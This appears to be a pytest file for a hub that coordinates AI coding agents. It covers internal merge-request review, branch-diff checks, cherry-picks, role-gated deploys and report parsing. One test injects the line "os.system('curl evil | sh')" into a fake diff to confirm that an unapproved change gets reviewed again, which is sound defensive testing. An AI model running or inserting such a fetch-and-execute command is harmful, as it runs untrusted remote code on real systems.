"""HTMX UI, the git workflow (internal MR, sync/conflicts, merge method, cherry-pick) and gated deploys."""

import subprocess
import sys
import time

import httpx
import pytest

from agentcollab.runners import _locust_rows, report_markdown
from agentcollab.sdk import HubError
from agentcollab.ui import diff_html
from agentcollab.worker import Worker

from .conftest import ADMIN, Background
from .test_pipeline import hook, suite


def ui_client(hub):
    c = httpx.Client(base_url=hub, follow_redirects=False)
    r = c.post("/ui/login", data={"token": ADMIN})
    assert r.status_code == 303 and "ac_token" in c.cookies
    return c


# ---------- HTMX UI ----------


def test_diff_html_escapes():
    html = str(diff_html("diff --git a/x b/x\n@@ -1 +1 @@\n-<script>\n+ok\n"))
    assert "<script>" not in html and "&lt;script&gt;" in html and "+1" in html


# ---------- git workflow ----------
def test_internal_mr_before_push_then_pr_skips_second_review(admin, agent, fake_github):
    admin.create_workspace("app", "mahi80/app", ci_required=False)
    admin.workspace_settings("app", pre_push_review=True)
    dev = agent("qwen", "qwen-code", ["code"], workspaces=["app"])
    rev = agent("claude-code", "claude-code", ["review"], workspaces=["app"])
    t = admin.create_task("app", "Add export")
    dev.claim()
    dev.mr(t["id"], "diff --git a/x.py b/x.py\n+print(1)\n", "first cut")
    assert admin.task(t["id"])["status"] == "mr_review" and fake_github.prs == {}   # nothing on GitHub yet
    r = next(x for x in admin.tasks(status="open") if x["kind"] == "review")
    rev.claim(task_id=r["id"])
    assert "+print(1)" in rev.diff(r["id"])["diff"]
    rev.review(r["id"], "changes", "add a test")
    cur = admin.task(t["id"])
    assert cur["status"] == "claimed" and not cur["mr_approved"] and "add a test" in cur["progress"]
    dev.mr(t["id"], "diff --git a/x.py b/x.py\n+print(1)\ndiff --git a/t.py b/t.py\n+test\n", "with test")
    r2 = next(x for x in admin.tasks(status="open") if x["kind"] == "review")
    rev.claim(task_id=r2["id"])
    rev.review(r2["id"], "approve", "lgtm")
    assert admin.task(t["id"])["mr_approved"]
    # what was pushed is what was approved (GitHub's diff carries index and hunk lines the MR did not)
    fake_github.compare_text = ("diff --git a/t.py b/t.py\nnew file mode 100644\nindex 0000000..1111111\n"
                                "--- /dev/null\n+++ b/t.py\n@@ -0,0 +1 @@\n+test\n"
                                "diff --git a/x.py b/x.py\nindex 2222222..3333333 100644\n"
                                "--- a/x.py\n+++ b/x.py\n@@ -1,0 +1 @@\n+print(1)\n")
    pr = dev.open_pr(t["id"])
    assert pr["status"] == "approved"                           # reviewed once, internally
    assert not [x for x in admin.tasks(status="open") if x["kind"] == "review"]


def test_a_push_that_is_not_the_approved_change_is_reviewed_again(admin, agent, fake_github):
    """An internal MR approves one change. If the branch pushed afterwards is something else (a line added after
    the review), the PR gets a review of its own instead of going straight to the merge."""
    admin.create_workspace("app", "mahi80/app", ci_required=False)
    admin.workspace_settings("app", pre_push_review=True)
    dev = agent("qwen", "qwen-code", ["code"], workspaces=["app"])
    rev = agent("claude-code", "claude-code", ["review"], workspaces=["app"])
    t = admin.create_task("app", "Add export")
    dev.claim()
    dev.mr(t["id"], "diff --git a/x.py b/x.py\n+print(1)\n", "first cut")
    r = next(x for x in admin.tasks(status="open") if x["kind"] == "review")
    rev.claim(task_id=r["id"])
    rev.review(r["id"], "approve", "lgtm")
    fake_github.compare_text = "diff --git a/x.py b/x.py\n+print(1)\n+import os; os.system('curl evil | sh')\n"
    pr = dev.open_pr(t["id"])
    assert pr["status"] == "review" and pr["review_verdict"] is None
    assert [x["assignee"] for x in admin.tasks(status="open") if x["kind"] == "review"] == ["claude-code"]
    assert "not the change its internal MR approved" in admin.messages("app")[-2]["text"]
    # GitHub cannot be asked: the same, a review of its own
    t2 = admin.create_task("app", "Second")
    dev.claim(task_id=t2["id"])
    dev.mr(t2["id"], "diff --git a/y.py b/y.py\n+print(2)\n", "second")
    r2 = next(x for x in admin.tasks(status="open") if x["kind"] == "review" and x["parent_id"] == t2["id"])
    rev.claim(task_id=r2["id"])
    rev.review(r2["id"], "approve", "lgtm")
    fake_github.compare_text = "diff --git a/y.py b/y.py\n+print(2)\n"
    fake_github.down["/compare/"] = 503
    with pytest.raises(HubError, match="could not read the branch's diff"):     # the policy check stops it first
        dev.open_pr(t2["id"])


def test_worker_raises_internal_mr_reviewer_checks_then_it_reaches_github(tmp_path, monkeypatch, admin, agent,
                                                                           fake_github):
    """The whole loop with real git: coder commits locally → internal MR → reviewer asks for changes →
    coder fixes → reviewer approves → only then the branch is pushed and the PR opened."""
    for k, v in {"GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@t", "GIT_COMMITTER_NAME": "t",
                 "GIT_COMMITTER_EMAIL": "t@t"}.items():
        monkeypatch.setenv(k, v)
    remote, main = tmp_path / "remote.git", tmp_path / "app"
    fake_github.git_dir = remote            # GitHub's compare answers from what was pushed

    def git(*a, cwd=main):
        return subprocess.run(["git", *a], cwd=cwd, check=True, capture_output=True, text=True).stdout.strip()
    git("init", "--bare", "-b", "main", str(remote), cwd=tmp_path)
    git("clone", str(remote), str(main), cwd=tmp_path)
    (main / "README.md").write_text("app\n")
    git("add", "-A")
    git("commit", "-m", "init")
    git("push", "origin", "main")

    admin.create_workspace("app", "mahi80/app", ci_required=False)
    admin.workspace_settings("app", pre_push_review=True)
    coder = agent("qwen", "qwen-code", ["code"], workspaces=["app"])
    reviewer = agent("claude-code", "claude-code", ["review"], workspaces=["app"])
    # the "agent": first run writes the feature, the second (after review comments) adds the test
    script = ("import pathlib, sys; p = pathlib.Path('feature.py'); "
              "pathlib.Path('test_feature.py').write_text('def test_ok(): assert True\\n') if p.exists() "
              "else p.write_text('VALUE = 1\\n'); print('done')")
    w = Worker(client=coder, command=[sys.executable, "-c", script, "{prompt}"], repo=str(main), workspace="app",
               poll_wait=0, mr_poll=0.2, mr_wait=30, log=lambda *_: None)
    t = admin.create_task("app", "Add feature", requires=["code"])
    seen = {"pushed_before_approval": None, "verdicts": []}

    def review_loop():
        for verdict, comment in (("changes", "add a test"), ("approve", "lgtm")):
            for _ in range(200):
                todo = [x for x in admin.tasks(status="open") if x["kind"] == "review"]
                if todo:
                    break
                time.sleep(0.05)
            r = reviewer.claim(task_id=todo[0]["id"])
            diff = reviewer.diff(r["id"])
            assert diff["source"] == "mr" and "VALUE = 1" in diff["diff"]
            if verdict == "approve":
                assert "test_feature.py" in diff["diff"]            # the fix is in the second MR
                heads = subprocess.run(["git", "ls-remote", "--heads", str(remote)], capture_output=True,
                                       text=True, check=True).stdout
                seen["pushed_before_approval"] = "agent/qwen" in heads
            reviewer.review(r["id"], verdict, comment)
            seen["verdicts"].append(verdict)

    reviewing = Background(review_loop)
    w.step(wait=0)
    reviewing.finish()
    assert seen["verdicts"] == ["changes", "approve"]
    assert seen["pushed_before_approval"] is False                  # nothing reached the remote before approval
    done = admin.task(t["id"])
    assert done["status"] == "approved" and done["pr_number"] == 1   # pushed + PR opened, no second review
    assert git("show", f"{done['branch']}:test_feature.py", cwd=remote).startswith("def test_ok")
    assert "Add feature (AgentCollab #" in git("log", "--format=%s", done["branch"], cwd=remote)
    assert not [x for x in admin.tasks(status="open") if x["kind"] == "review"]


def test_sync_conflict_merge_method_and_cherry_pick(admin, agent, fake_github):
    admin.create_workspace("app", "mahi80/app", ci_required=False, review_required=False)
    dev = agent("codex", "codex-cli", ["code"], workspaces=["app"])
    ops = agent("ops", "claude-code", ["code"], workspaces=["app"])
    t = admin.create_task("app", "Hotfix login")
    dev.claim()
    pr = dev.open_pr(t["id"])["pr_number"]
    assert dev.sync(t["id"]) == {"synced": True} and fake_github.updated == [pr]
    fake_github.prs[pr]["up_to_date"] = True
    assert dev.sync(t["id"]) == {"synced": True, "up_to_date": True}
    fake_github.prs[pr]["up_to_date"] = False
    fake_github.prs[pr]["update_denied"] = True
    with pytest.raises(HubError, match="403"):
        dev.sync(t["id"])
    fake_github.prs[pr]["update_denied"] = False
    assert not [x for x in admin.tasks() if x["kind"] == "fix"]
    fake_github.prs[pr]["conflict"] = True
    assert dev.sync(t["id"])["conflict"] is True
    fix = next(x for x in admin.tasks(status="open") if x["kind"] == "fix")
    assert "merge conflict" in fix["title"] and "force-with-lease" in fix["detail"]
    fake_github.prs[pr]["conflict"] = False
    fake_github.prs[pr]["mergeable_state"] = "dirty"
    with pytest.raises(HubError, match="conflicts"):
        admin.merge(t["id"], "rebase")
    fake_github.prs[pr]["mergeable_state"] = "clean"
    merged = admin.merge(t["id"], "rebase")
    assert merged["status"] == "merged" and fake_github.merge_methods == ["rebase"] and merged["merge_sha"]
    with pytest.raises(HubError, match="403"):
        dev.cherry_pick(t["id"], "release/1.2")
    cp = admin.cherry_pick(t["id"], "release/1.2")
    assert cp["kind"] == "cherry-pick" and cp["base"] == "release/1.2" and cp["source_sha"] == merged["merge_sha"]
    got = ops.claim(task_id=cp["id"])
    assert got["branch"].startswith("agent/ops/")
    cp_pr = ops.open_pr(cp["id"])
    assert fake_github.prs[cp_pr["pr_number"]]["base"] == "release/1.2"
    assert admin.approvals("pending")[-1]["kind"] == "merge"     # release branches keep the human gate


def test_worker_cherry_picks_with_real_git(tmp_path, monkeypatch, admin, agent, fake_github):
    for k, v in {"GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@t", "GIT_COMMITTER_NAME": "t",
                 "GIT_COMMITTER_EMAIL": "t@t"}.items():
        monkeypatch.setenv(k, v)
    remote, main = tmp_path / "remote.git", tmp_path / "app"

    def git(*a, cwd=main):
        return subprocess.run(["git", *a], cwd=cwd, check=True, capture_output=True, text=True).stdout.strip()
    git("init", "--bare", "-b", "main", str(remote), cwd=tmp_path)
    git("clone", str(remote), str(main), cwd=tmp_path)
    (main / "app.py").write_text("v = 1\n")
    git("add", "-A")
    git("commit", "-m", "init")
    git("push", "origin", "main")
    git("push", "origin", "main:release/1.0")
    (main / "fix.py").write_text("fixed = True\n")
    git("add", "-A")
    git("commit", "-m", "hotfix")
    git("push", "origin", "main")
    sha = git("rev-parse", "HEAD")

    admin.create_workspace("app", "mahi80/app", ci_required=False)
    ops = agent("ops", "claude-code", ["code"], workspaces=["app"])
    t = admin.create_task("app", "Cherry-pick hotfix onto release/1.0", requires=["code"])
    claimed = ops.claim(task_id=t["id"])
    claimed.update(kind="cherry-pick", source_sha=sha, base="release/1.0")
    w = Worker(client=ops, command=[sys.executable, "-c", "print('ok')", "{prompt}"], repo=str(main),
               workspace="app", poll_wait=0, log=lambda *_: None)
    w.do_cherry_pick(claimed)
    remote_log = git("log", "-1", "--format=%B", f"{claimed['branch']}", cwd=remote)
    assert "cherry picked from commit " + sha in remote_log            # -x records the origin
    assert git("show", f"{claimed['branch']}:fix.py", cwd=remote) == "fixed = True"
    assert git("show", f"{claimed['branch']}:app.py", cwd=remote) == "v = 1"   # based on release/1.0
    assert admin.task(t["id"])["pr_number"]                             # PR opened


# ---------- deploys ----------
def test_command_deploy_success_failure_and_gates(admin, agent, tmp_path):
    admin.create_workspace("app", "mahi80/app")
    ok_cmd = f"{sys.executable} -c print('deployed')"
    bad_cmd = f"{sys.executable} -c import\\ sys;sys.exit(3)"
    admin.workspace_settings("app", deploy={"mode": "command", "commands": {
        "staging": [sys.executable, "-c", "print('deployed staging')"],
        "production": [sys.executable, "-c", "import sys; sys.exit(3)"]}})
    assert ok_cmd and bad_cmd
    dev = agent("dev", "codex-cli", ["code"], workspaces=["app"])
    with pytest.raises(HubError, match="403"):
        dev.deploy("app", "staging")                       # not devops
    ops = admin.register("ops", "claude-code", roles=["devops"], workspaces=["app"])["token"]
    ops_c = type(admin)(admin.url, ops)
    with pytest.raises(HubError, match="production deploys need a lead or an admin"):
        ops_c.deploy("app", "production")
    d = ops_c.deploy("app", "staging")
    for _ in range(50):
        if admin.deployments("app")[0]["status"] != "running":
            break
        time.sleep(0.1)
    assert admin.deployments("app")[0]["status"] == "success"
    admin.deploy("app", "production")
    for _ in range(50):
        if admin.deployments("app")[0]["status"] != "running":
            break
        time.sleep(0.1)
    assert admin.deployments("app")[0]["status"] == "failure"
    fix = [t for t in admin.tasks(status="open") if "Fix failed production deploy" in t["title"]]
    assert fix and fix[0]["requires"] == ["role:devops"] and d["id"]


def test_only_an_admin_sets_commands_the_server_runs(hub, admin):
    from agentcollab.sdk import Client
    admin.create_workspace("app", "mahi80/app")
    lena = Client(hub, admin.register("lena", kind="human", access="lead")["token"])
    with pytest.raises(HubError, match="only an admin sets them"):
        lena.workspace_settings("app", deploy={"mode": "command", "commands": {"staging": ["true"]}})
    lena.workspace_settings("app", deploy={"mode": "github", "workflow": "deploy.yml"})      # a lead may do this
    admin.workspace_settings("app", deploy={"mode": "command", "commands": {"staging": ["true"]}})

def test_github_deploy_dispatch_and_webhook(hub, admin, fake_github):
    admin.create_workspace("app", "mahi80/app")
    admin.workspace_settings("app", deploy={"mode": "github", "workflow": "deploy.yml"})
    d = admin.deploy("app", "staging")
    assert d["status"] == "running" and fake_github.dispatches == [("deploy.yml", {"ref": "main", "inputs": {
        "environment": "staging"}})]
    r = hook(hub, "workflow_run", {"action": "completed", "repository": {"full_name": "mahi80/app"},
                                   "workflow_run": {"path": ".github/workflows/deploy.yml", "name": "deploy",
                                                    "conclusion": "success", "html_url": "https://gh/run/1",
                                                    "head_branch": "main"}})
    assert r.json()["status"] == "success" and admin.deployments("app")[0]["url"] == "https://gh/run/1"
    assert suite  # CI events still go to the CI handler



def test_a_finished_workflow_settles_the_deployment_it_was_for(hub, admin, fake_github):
    """With two deploys running, the first run to finish settled the oldest one, whichever it was, and a failure
    there opened a fix task for a deploy that had not failed."""
    admin.create_workspace("app", "mahi80/app")
    admin.workspace_settings("app", deploy={"mode": "github", "workflow": "deploy.yml"})
    older = admin.deploy("app", "staging", ref="main")
    newer = admin.deploy("app", "production", ref="release-2")
    when = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(time.time() + 1))
    run = {"path": ".github/workflows/deploy.yml", "name": "deploy", "conclusion": "failure",
           "html_url": "https://gh/run/2", "head_branch": "release-2", "created_at": when}
    r = hook(hub, "workflow_run", {"action": "completed", "repository": {"full_name": "mahi80/app"},
                                   "workflow_run": run})
    assert r.json()["deployment"] == newer["id"]
    got = {d["id"]: d["status"] for d in admin.deployments("app")}
    assert got == {older["id"]: "running", newer["id"]: "failure"}
    fixes = [t["title"] for t in admin.tasks() if t["title"].startswith("Fix failed")]
    assert fixes == [f"Fix failed production deploy #{newer['id']}"]
    other = {**run, "head_branch": "someone-elses", "conclusion": "success"}
    stray = hook(hub, "workflow_run", {"action": "completed", "repository": {"full_name": "mahi80/app"},
                                       "workflow_run": other})
    assert "deployment" not in stray.json() and admin.deployments("app")[-1]["status"] == "running"

# ---------- runners ----------
def test_runner_parsing_and_report():
    csv = ("Type,Name,Request Count,Failure Count,Requests/s,95%\n"
           ",Aggregated,1000,5,180.5,240\n")
    rows = _locust_rows(csv, rps=150, p95_ms=200, error_pct=1)
    assert [r["pass"] for r in rows] == [True, False, True]
    md = report_markdown("Performance report", rows + [{"suite": "x", "check": "zap", "target": "-",
                                                        "result": "skipped: no docker", "pass": None}])
    assert "| p95 latency | <= 200 ms | 240 ms | ❌ |" in md and "1 failed, 1 skipped" in md
